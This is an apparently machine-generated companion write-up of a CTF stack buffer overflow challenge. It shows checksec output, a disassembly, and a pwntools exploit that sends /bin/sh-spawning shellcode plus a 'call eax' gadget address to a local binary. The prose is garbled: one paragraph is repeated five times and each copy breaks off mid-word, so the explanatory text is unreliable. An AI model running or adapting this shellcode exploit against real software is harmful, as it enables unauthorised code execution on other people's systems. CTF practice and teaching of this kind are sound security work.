# Simple Buffer Overflow

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F7919E7D4DE68EA9`
> Repository: Hope0351/CTF-collection
> Original path: 01-pwn/archives/PwnLand/BufferOverflows/Basic Overflow/basic_overflow.md
> Source: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/BufferOverflows/Basic%20Overflow/basic_overflow.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** CTF Collection
**Difficulty:** 

## Description

If a binary has none of the following protections which simply means you can tweak with accordingly. To use the binary for your own advantage, either you create a shellcode which can be pushed onto stack and since the stack is executable(NX disabled) yi can use it call your shellcode. Shellcode can be found on shell-storm or even exploitdb. Example We have a binary, which takes a buffer and have the main:- Checking for gadgets to jump on stack and execute the shellcode. Using ropper we found 0x080483bf: call eax; which will call the eax and hence, the shellcode will be at eax ad calling it out will execute the shellcode. Using, gdb we can get the buffer offset and create the following exploi

## Concept

If a binary has none of the following protections which simply means you can tweak with accordingly. To use the binary for your own advantage, either you create a shellcode which can be pushed onto stack and since the stack is executable(NX disabled) yi can use it call your shellcode. Shellcode can be found on shell-storm or even exploitdb. Example We have a binary, which takes a buffer and have the main:- Checking for gadgets to jump on stack and execute the shellcode. Using ropper we found 0x080483bf: call eax; which will call the eax and hence, the shellcode will be at eax ad calling it out will execute the shellcode. Using, gdb we can get the buffer offset and create the following exploi

## Objective

Reproduce the documented solution for Simple Buffer Overflow and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 32bit Binary
- 32bit Binary (command 2)
- 32bit Binary (command 3)

## Tools

python, pwntools, gdb

## Phases

### analysis: 32bit Binary

If a binary has none of the following protections which simply means you can tweak with accordingly. To use the binary for your own advantage, either you create a shellcode which can be pushed onto stack and since the stack is executable(NX disabled) yi can use it call your shellcode. Shellcode can be found on shell-storm or even exploitdb. Example We have a binary, which takes a buffer and have the main:- Checking for gadgets to jump on stack and execute the shellcode. Using ropper we found 0x0

```bash
Arch:     i386-32-little
    RELRO:    No RELRO
    Stack:    No canary found
    NX:       NX disabled
    PIE:      No PIE
```

### analysis: 32bit Binary (command 2)

If a binary has none of the following protections which simply means you can tweak with accordingly. To use the binary for your own advantage, either you create a shellcode which can be pushed onto stack and since the stack is executable(NX disabled) yi can use it call your shellcode. Shellcode can be found on shell-storm or even exploitdb. Example We have a binary, which takes a buffer and have the main:- Checking for gadgets to jump on stack and execute the shellcode. Using ropper we found 0x0

Documented artifact:
Dump of assembler code for function main:
   0x080483c4 :	push   ebp
   0x080483c5 :	mov    ebp,esp
   0x080483c7 :	and    esp,0xfffffff0
   0x080483ca :	sub    esp,0x50
   0x080483cd :	lea    eax,[esp+0x10]
   0x080483d1 :	mov    DWORD PTR [esp],eax
   0x080483d4 :	call   0x80482e8 
   0x080483d9 :	leave  
   0x080483da :	ret

### analysis: 32bit Binary (command 3)

If a binary has none of the following protections which simply means you can tweak with accordingly. To use the binary for your own advantage, either you create a shellcode which can be pushed onto stack and since the stack is executable(NX disabled) yi can use it call your shellcode. Shellcode can be found on shell-storm or even exploitdb. Example We have a binary, which takes a buffer and have the main:- Checking for gadgets to jump on stack and execute the shellcode. Using ropper we found 0x0

```python
from pwn import *

p = process("./stack5")

sh = '\x83\xc4\x10\x31\xc0\x31\xdb\xb0\x06\xcd\x80\x53\x68/tty\x68/dev\x89\xe3\x31\xc9\x66\xb9\x12\x27\xb0\x05\xcd\x80\x31\xc0\x50\x68//sh\x68/bin\x89\xe3\x50\x53\x89\xe1\x99\xb0\x0b\xcd\x80'

payload =  sh + "A"*18 + p32(0x080483bf)
p.sendline(payload)
```

## Source

- Repository: `Hope0351/CTF-collection`
- Path: `01-pwn/archives/PwnLand/BufferOverflows/Basic Overflow/basic_overflow.md`
- Commit: `e11efb67c3cc20678541ccef948f8fdc52ea764d`
- URL: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/BufferOverflows/Basic%20Overflow/basic_overflow.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
